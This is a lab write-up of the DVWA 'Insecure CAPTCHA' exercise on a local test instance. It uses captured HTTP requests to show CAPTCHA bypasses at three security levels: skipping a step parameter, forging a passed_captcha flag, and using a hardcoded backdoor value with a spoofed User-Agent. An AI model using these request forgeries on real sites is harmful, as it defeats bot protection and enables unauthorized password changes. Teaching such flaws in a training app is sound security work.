# DVWA - Insecure CAPTCHA

A CAPTCHA is a program that can tell whether its user is a human or a computer. You've probably seen them - colourful images with distorted text at the bottom of Web registration forms. CAPTCHAs are used by many websites to prevent abuse from "bots", or automated programs usually written to generate spam. No computer program can read distorted text as well as humans can, so bots cannot navigate sites protected by CAPTCHAs. CAPTCHAs are often used to protect sensitive functionality from automated bots. Such functionality typically includes user registration and changes, password changes, and posting content. In this example, the CAPTCHA is guarding the change password functionality for the user account. This provides limited protection from CSRF attacks as well as automated bot guessing.

Objective: change the current user's password in a automated manner because of the poor CAPTCHA system.

## Security Level: Low

First, we must add a reCAPTCHA key for the module to work properly. We generate one:

![alt text](pics/ic_lowSec1.png)

and add the private and public keys to the `compose.yml` file.

We are presented with a password change form with three screens:

![alt text](pics/ic_lowSec2.png)

The second screen with another change button is a little weird. Using Burp to see the request, we see:

```
POST /vulnerabilities/captcha/ HTTP/1.1
Host: localhost:4280
Content-Length: 2405
Cache-Control: max-age=0
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
Origin: http://localhost:4280
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: http://localhost:4280/vulnerabilities/captcha/
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=f5c3334ed649e35dcdef5e9ec5738a17; security=low
Connection: keep-alive

step=1&password_new=password&password_conf=password&g-recaptcha-response=0cAFcWeA404D944kA19cV3QtFoqUiRPRqbBorWlh6cE5ovdf_AcLP_9vmp0brnwSjxh6OyRdmiInj2P00JIF2MJvsAZBkyCklPM_P9MX4Rdb8Bc5kdTtATQ-0NQ0asJExatvyPshxnFlKgurLVGFkQ5PvHKiFbclooDUj3mYA0Dy45ddF9XXMYpgitDA24D4juaxmssyKWJtV8Hv2tJyqUByhUlSSBP-RV_0xf8q7VmlBiZb_FvANAt8-z6HZaLexwZP8cMpWz4yyOafLbyUgvoR4j-ljTmxCw5KEMQsH5dscXKR88hWc_uLh4U5LJaMte0pw74F-Kru4An4XVftpNA0UpJRMbCVRmBzh-GBS-T2gBHuqHBwD3ux4ZB5LuPa-nQIRzLtRcwD3_SmCsXNZnW2Iyflabw87ZXMD-w_49S7d1GUcudzNcAtyc1om70VgEZ0aCZPmnOzXqPGn9NF2kkjZwa4PDdwG-kNAj1DBjcEyjW-PgojABX1LEesALHT5WC3JN2KC6mhjqmiSIiVucp0rdGs70s_gF7H4Wjht8H8GgFH4r6YLYhin0zunz2u2Y_tUSiPlIvtwZcKiWzM-qg4XUqrc0YBrswNRcDASwx9fQM_50s6TGQTDRe9EFglp2OpaJAXNVfLCfggBh_pZC7bsTGFLZ6jU_pKsdsngAveKsipVH_vUOySeTkaDqjLM-G3XJYcoNMNqTKzVuFlXPOsPhevqBqL8f2EiQZBuCiZXDR4aNmF11CDQ5GWA4jsVnusJtj9EL1EPZLe5PylC8Ll1LXNPo4ubCu9JAf99bQG8e0cGyFeIGG-GX7t9ITHJi0XLo1cwuIyMCFjhhUEt5eOf7wm1sZkxeZRo0_mXjFQUvEgzU1i3xVRKteRRi0leTWJr4kWnPD6YDpzxgSm2LQhZYzkqHUDJkS9LuJ_iCfgq4zgi90ppzUWfl6i8Lq9T0zbNVQRlwKTj1modadJmc9_QBZZCeX44UKqmlAEc93OWWSaE6UYjXGnZtpslK52IaQCZd7TqIFyPx4cKS33X6aHCEmaPPItRpO7daV5kUTFGnPFlMeQhHJ1LupcQzpPIhqGDBfutwYymgHdX2d54UzGlGEwGJ4ljwSOaUm9jsDufygD-kuyVZDyU9y4Ovyf05Dz9b89zDwTy1UDUFLZZgZC_-9j9b5dATtKUdRifAM1LOYVPNbdnthSBpRbHIrHqIXybhgqyWEvdt-q2oNAr24BItk3tqdMjh-QLM8ayL-KIW56h72cXR0SDJXdCqWjJb671F_cWAgXRyL1DGhL2_x81doEoEUaYc5RSmvnW-yjJ0Net7c0AUXd-Z34S9KkmSpujvxE8VokYEfWrVYxAohtu_7Qh9loMHB_FevYIpEqoyOJ4cC4-wLu-RujyOgGHGfU5cIyUbrerIs0u33kPHtR6sinIZLhW_HEMtPKX1a1njikUo-NDUJUrCzRGYeYl7wHDLt8FshM6lpR_IEhrAt4Pu6Lvxjw2GzpxPm14SCb0xXXpP_81NmDEJaH6Bbjluq79lWlOam0qq4Q3IXUzpfKHldHOcVhQZJivMjxF41uEJEcKNRLR_INAJ8IrxxeeHiXr0Uz0nmXgh_ccVTR2967KbgeiDuTvdxmOJaLsIhdt0uwx_w5OhxxG7GTGqtXtX4e35zORrtSSbKufxen8cJuwH4Z3XS71ZR7Oh20KYnYNzrEDVhU49BZo0e6jFCB2LrDCZqApRRIZwswGWUmzJ4BnwbhCgylwnxw4eYFs1IVIcWYQkI6z2wLQrJ9bfFv_GmzXKFP1um8Uwp3KfhtDJ3YNL3zSrj_Ws_ZzUH0RADJUO7KEGOedlRYZLJdH9IUVuXE25m7wyxY7v2eHgl9fLaybHaKQtfdFzcRcsbzsOEeRAqCGa1iiUi5r1mbSfMBaqIqgSP8z51tYARaUXXT51ioVKRvmzURs5McM01ShbQ8GenWnhr18MJIQ4qK7T2-QCR6BWk2VKspmMaTr4gjSUkGztR5xUNWKJJWAtEkBRKFc5GpiE3vlJgxq8gHWWEtIoiVnhOOhDTf85Mh2Nl41XcMXd_oWhf3Evwe9IWHCE4vIo1Yj02HsWvIIcUBYuSzK-KZq41Np_pfIjn3mbLqkY2sH5gk7fVooLeXzSk-vU827QZHPbFtUDUaGWLwOo0MWIKVbsuent5g1yttIDWOGCV6YsnKmDTMpMF6RZTOE71zj3ECPgh938Xbl6fV059MP0gGUljntjx9pOThnWQA62IT21doPl2jRGtEjo_gVmfr-gaXML8rCcFRMmUDraS_RGK_eY2UlZd09H&Change=Change
```

```
POST /vulnerabilities/captcha/ HTTP/1.1
Host: localhost:4280
Content-Length: 65
Cache-Control: max-age=0
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
Origin: http://localhost:4280
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: http://localhost:4280/vulnerabilities/captcha/
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=f5c3334ed649e35dcdef5e9ec5738a17; security=low
Connection: keep-alive

step=2&password_new=password&password_conf=password&Change=Change
```

On submission of the first form, a request with parameter `step=1` is sent. This request is to check the CAPTCHA. On the submission of the second form, a request with parameter `step=2` is sent. Note how the CAPTCHA token is missing in this request. The developer was very likely trying to 'seperate concerns' when developing the web app, hence the multiple screens - one for CAPTCHA, one for password change. However, since HTTP is stateless, these requests are executed in isolation - based only on the parameters provided in that specific request; it does not enforce a strict sequence of events. Therefore, we can bypass the CAPTCHA by entering a new password on the first form, submitting without doing the CAPTCHA, changing the parameter `step=1` to `step=2`, and then forwarding the request:

```
POST /vulnerabilities/captcha/ HTTP/1.1
Host: localhost:4280
Content-Length: 93
Cache-Control: max-age=0
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
Origin: http://localhost:4280
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: http://localhost:4280/vulnerabilities/captcha/
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=f5c3334ed649e35dcdef5e9ec5738a17; security=low
Connection: keep-alive

step=2&password_new=password123&password_conf=password123&g-recaptcha-response=&Change=Change
```

On submission, we do not see the second form at all, and get the third screen:

![alt text](pics/ic_lowSec3.png.png)

## Security Level: Medium

When trying the same method for using the Low Security Level, we get an error: 'You have not passed the CAPTCHA.' However, looking at the request sent on submission of the second form: 

```
POST /vulnerabilities/captcha/ HTTP/1.1
Host: localhost:4280
Content-Length: 85
Cache-Control: max-age=0
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
Origin: http://localhost:4280
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: http://localhost:4280/vulnerabilities/captcha/
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=f5c3334ed649e35dcdef5e9ec5738a17; security=medium
Connection: keep-alive

step=2&password_new=password&password_conf=password&passed_captcha=true&Change=Change
```

There is a new paramater included, `passed_captcha`. This is a poor attempt at state management, and to bypass it we simply so the same thing as in the low security level, but additionally add the new parameter to the request. This is successful.

## Security Level: High

In the high security level, there is no longer the two step process. Only one form submission:

```
POST /vulnerabilities/captcha/ HTTP/1.1
Host: localhost:4280
Content-Length: 2535
Cache-Control: max-age=0
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
Origin: http://localhost:4280
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: http://localhost:4280/vulnerabilities/captcha/
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=f5c3334ed649e35dcdef5e9ec5738a17; security=high
Connection: keep-alive

step=1&password_new=password&password_conf=password&g-recaptcha-response=0cAFcWeA4ihCr5eXuwO7tfAOqHleGG6hi5VPinZ2af1GNgRRB7BhRyvk5ODn6n-r3yr8zU3KWwrPynWYxoGi-R7v_I4Ziw6pKm8wymkWF04a-ZCnBgYXw794EtrlCG88mYkLDyEqb0hqd5FxGMwV1OYWXpVKJ8q2Z-KDOZWD1XUFBSkRQGYttEVdHLlBtWZ_6Jm7KJW5aPyCNpvyxtte282H9rG5YDM8TmvJSow0JawRlTpuRCaBJYCjF1rxb18D1ZLjp3Vt6gvu5XOOe1opargR3nixRm1BBJRGCOUcoivSZlQxBB4YPppTTXQ7QZqU3_Uz0nZcG0M13sD0MRd4FDApwHoQMSXEt5RmkiHzPZF06voW2skR8em6_L1ZJgDvk14hpV_IdPrL5E741KgaSHrBjfpP7E3_DHjCncnySTK6wyxdszESOuJMiXzKbaPRtu1ZRMNyZ5y7nkE4GDP7k3QRjL0SLA9IffyxZ9LQWDFrwFr105cjuyfM5mgUJziE9asXlUJacMW0YmZzvpQn2PyMKPJixNwzLXgCS4xgfjqfutjCjT39g5hXJ3Y4fghKXIwApP1IcmGM03VvCe7x2iVERl4wJ_pNSkwLdeq3Ib6R6Rw94DW9W9Yqa11f_pxZpXKjqMlhzKt3VNU6Y1s6g4uYuCsgEsygQRpI51JmSnJCNJIj4vBwV6CfGTN3UnhvroRM8OOm3VYL-Pz2dtYfznT1Wxcddsrn25U5YdM1-gFU5K3sy73egBjV1mSwJ9h6TqcoPcWLztbr9RaHsYAWZjdb-QHkU4ouIyGioew3wI6AeQu7ip_hXcKasQfNojt2uFjEZXyo7LjnSbihuZ2CymF8AZK3JL1EKTxpXA28u6KfaLx6gYn3YF0hxxX99ylOzvbNMExXkum7k1FMsuT2tLXp9X_k5hW_I7VMbknBb7TVBXDF88dij7z6gcu_oWRIs600TRoEGJO1kqMDjI6rM_mXQApiiSn-tCMfqScXfl0dbAwCzA7kH2-aZZVEMsGWOngSH8R_0RuPHVAo-2l5L12A6XJyqM_f8DN9ee2Mbb1IUEG-HWjDNBNzj__21y2Jh8-QDSwMwJVH1gKgiP7NI5F-aZ5-63d5A8hThr-rasYEd1USTMsFqx0Jx8zPjderLFYilB0ZdlmObbX6Q4m2Y7bqftM47oYJcjM35agN_m2vSRFQdEMyH4yeKui2PGRfhu0tbCckDk1acr5IhkuErD0-VKcEfOLdaijHmfyeUUmyO-L-WFSHfoc8BY0lIbQHc5W4cbSngz3UCutqqkxrBd5ji0lxvJt9gyRoMlUtQu0JTcHjjhe5ZKTzvLdMjDweBuKEyiS8v2L4-Wh0ieo2_t6kyPP38SARa9CwqrNp_WBKMFpOFzibMcFpz5Wkq7JcD9f4YplcMjioxotkU-AwfGBGoREmgXcXdEviucMrt4OlqG-CNCDvREEotxUdVhagv8uWxdLXAECxu8yJzO_65hjkF9IL1JIDJK-FHgWkpvbVrtOpU1U6SiYdK5wdPeNW3qzlPFDc6UtipSbEZMYGf9mCUsBlaPZhcqX-pqsTLMEVwU58DNrb00JRDKszZ0UVUl3qqP9JD4cc095Kzem4Icb6ASOZ3kATEHv0Di5DoSRWkWwMl5uRxvYtrSMCcvEqEMNFpkGt9O1Sq1Un_8hfqE-5BlkS4HOR5QjBY2sDVgkK5yNPoPUc_vpWH7iIzJtheKkS1jt9pmTeJorHoHtsGb5eiQBRRwjGDF260waTbR7UKo2cWvx0RXwcGHW4ruq2-jbScMOMAHj2FknxonqU2bV9RTMeABMhnS1xvrqp4gPFhvHwqWdW0rbkOkF4jj0vv3QptOhpm9yiGrSVZaB_li1eZNoIOqLyGWQQgJ_21BMrIKTHPkpjLqUjjh_k0_R4iEkf00HrN-JM-dBCvhICuXBKzFYPqvNJIizGxTnBeuUlLcRMQZ_eZuB9vPhZgiAjZPFPO-6XdTsYP6sOIh_3tHif_lpd9r6pXKQBMji72xkQWYX_RNqtKUX-Y_F2DCCZrMnUcbX3SINGiPZnz-2oRowHqleuq8jUuo2eyy-aX7MAoKcJNeMBL9bFEuImPqsgqR_CcgXrz0JMESDtGeKDo5xGEYYyYacECzcCjGQKRgRfPtXNF6-BXrVzYgWdERh604zR1CrauyQw9wP6aD7LV23e818aZYOiOh6NR6V7dxHhWNW5VUrIaNCvXsHqDWBjgc5PLzEj85gw4juKx1bgvX1_caOvm_yX6Gm3M4yQ8GdahcfUkLBlFjFqbSK__XWBV7atJM5zweWU-hdgTDxvqd8cDgz4KG4f5OXa9D3kIDv7PxuccjefNJh0EHtt7iAbH_BG19PTsnZrrB2uGJ75jEose5HbCtmYYGWA&user_token=af2c2ed6d15f90c39a4a4b833dff0dd2&Change=Change
```

There does not seem to be an obvious exploit available, so we turn to the [source code](https://github.com/digininja/DVWA/blob/5f1b933cc3824660ee6dbbb8bb1289cf057fba53/vulnerabilities/captcha/source/high.php).

> In a real-world scenario, we would not have such easy access to the source code (unless we were doing a secure code review). In that case, exploits would be found from accidental, Client-Side Information Disclosure, public repo leaks, fuzzing, etc.

There is a very obvious risk present:

```php
if (
		$resp || 
		(
			$_POST[ 'g-recaptcha-response' ] == 'hidd3n_valu3'
			&& $_SERVER[ 'HTTP_USER_AGENT' ] == 'reCAPTCHA'
		)
	)
```

This code introduces a hardcoded backdoor: any request that supplies the magic string `hidd3n_valu3` as the CAPTCHA response and spoofs the `User-Agent` to `reCAPTCHA` will bypass the CAPTCHA check entirely, regardless of whether a real CAPTCHA was solved. Therefore, if we intercept the submission request and set the `User-Agent` parameter to `reCAPTCHA` and the `g-recaptcha-response` value to `hidd3n_valu3`:

```
POST /vulnerabilities/captcha/ HTTP/1.1
Host: localhost:4280
Content-Length: 131
Cache-Control: max-age=0
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
Origin: http://localhost:4280
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: reCAPTCHA
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: http://localhost:4280/vulnerabilities/captcha/
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=f5c3334ed649e35dcdef5e9ec5738a17; security=high
Connection: keep-alive

step=1&password_new=password&password_conf=password&g-recaptcha-response=hidd3n_valu3&user_token=17925f75dbbb686c0410ec64dc9d6a52&Change=Change
```

The exploit is successful.

## Security Level: Impossible

In the impossible level, the developer has removed all avenues of attack. The process has been simplified so that data and CAPTCHA verification occurs in one single step. Alternatively, the developer could have moved the state variable server side (from the medium level), so the user cannot alter it.
